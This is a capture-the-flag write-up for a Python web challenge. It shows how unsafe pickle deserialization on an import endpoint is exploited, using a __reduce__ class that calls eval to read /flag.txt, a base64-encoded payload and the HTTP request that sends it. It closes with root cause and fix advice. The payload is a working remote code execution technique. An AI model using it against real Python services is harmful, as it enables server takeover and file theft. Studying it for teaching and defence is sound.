# Profile Vault Write-up

## Challenge Information

- Challenge name: `Profile Vault`
- Category: Web
- Goal: recover the flag from the server
- Flag: `FCTF{...}`

## Vulnerability Overview

This challenge is vulnerable to unsafe deserialization.

The application allows users to import profile settings through:

```text
POST /api/import
```

with a JSON body in the form:

```json
{"blob":"<base64>"}
```

The bug is that the server deserializes attacker-controlled data using Python `pickle`. Since `pickle` is not safe for untrusted input, we can craft a malicious object whose deserialization executes arbitrary Python code on the server.

## Step 1. Looking at the Available Functionality

From the challenge description, the service exposes two main endpoints:

- `GET /api/export`
- `POST /api/import`

The application is described as a profile settings vault where users can export and import profile data as a compact blob.

That is already suspicious, because a custom binary blob format combined with Python often leads to one of two problems:

- unsafe deserialization
- weak integrity checks on serialized data

## Step 2. Forming the Initial Hypothesis

The import endpoint accepts a base64 blob:

```json
{"blob":"<base64>"}
```

That strongly suggests the backend is:

1. base64-decoding the input
2. deserializing the decoded bytes into a Python object

If the application uses `pickle.loads()` on user-controlled input, code execution becomes possible during deserialization.

## Step 3. Building a Malicious Pickle Object

In Python, a common way to exploit unsafe pickle deserialization is by overriding `__reduce__()`.

The exploit object used here is:

```python
class Exploit:
    def __reduce__(self):
        expr = (
            '{"flag": __import__("pathlib").Path("/flag.txt").read_text(), '
            '"theme": "light", "language": "en", "timezone": "UTC"}'
        )
        return (eval, (expr,))
```

Why this works:

- when the object is unpickled, Python calls the function returned by `__reduce__()`
- here, that function is `eval`
- the supplied expression reads `/flag.txt`
- it also returns a normal-looking profile dictionary so the server can continue processing without crashing

As a result, the server deserializes the object, executes our expression, reads the flag, and places it into the returned profile data.

## Step 4. Encoding the Payload

The malicious object is serialized with `pickle.dumps()` and then base64-encoded:

```python
payload = pickle.dumps(Exploit(), protocol=4)
blob = base64.b64encode(payload).decode()
```

This produces a valid import blob that can be sent directly to `/api/import`.

## Step 5. Gateway Bootstrap

Like the other challenges in this environment, the service sits behind the FCTF gateway:

```text
gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=...
```

Before accessing the real challenge routes, the session must be initialized so the gateway sets:

```text
FCTF_Auth_Token
```

The exploit script performs this bootstrap step first:

```http
GET /?fctftoken=<gateway-token>
```

After that, the same session can reach the routed challenge application.

## Step 6. Triggering the Deserialization

Once the session is ready, we send:

```http
POST /api/import
Content-Type: application/json

{"blob":"<malicious-base64-pickle>"}
```

The server deserializes the blob and returns a JSON response containing the imported profile.

Because the malicious object injected a `flag` field into the returned dictionary, the response includes the flag directly inside:

```json
{
  "profile": {
    "flag": "FCTF{...}",
    "theme": "light",
    "language": "en",
    "timezone": "UTC"
  }
}
```

## Step 7. Exploit Script

The exploit script is available here:

- [solve.py](</d:/ctf/iahn/Profile Vault/solve.py>)

Its workflow is:

1. parse the gateway URL
2. bootstrap the session through the gateway
3. build a malicious pickle object
4. base64-encode the serialized payload
5. send it to `/api/import`
6. extract the flag from the returned profile

Run it with:

```powershell
cd "d:\ctf\iahn\Profile Vault"
python solve.py
```

## Step 8. Root Cause

The root issue is deserializing untrusted data with `pickle`.

This is inherently dangerous because `pickle` is not a data-only format. It is capable of reconstructing arbitrary Python objects and invoking functions during deserialization.

So if attacker-controlled bytes reach something like:

```python
pickle.loads(user_input)
```

the attacker can often achieve arbitrary code execution.

## Step 9. How to Fix It

The correct fix is simple:

1. never use `pickle` for untrusted client input
2. use a safe serialization format such as JSON
3. validate the expected schema strictly after decoding
4. if integrity matters, sign the exported blob separately instead of trusting serialized Python objects

For example, profile import/export should use plain JSON:

```python
json.loads(user_input)
```

instead of:

```python
pickle.loads(user_input)
```

## Conclusion

This challenge is a classic unsafe deserialization vulnerability in Python.

The exploitation flow was:

1. bootstrap access through the gateway
2. craft a malicious pickle object with `__reduce__()`
3. base64-encode the serialized payload
4. send it to `/api/import`
5. read the flag from the deserialized response

Final flag:

```text
FCTF{...}
```
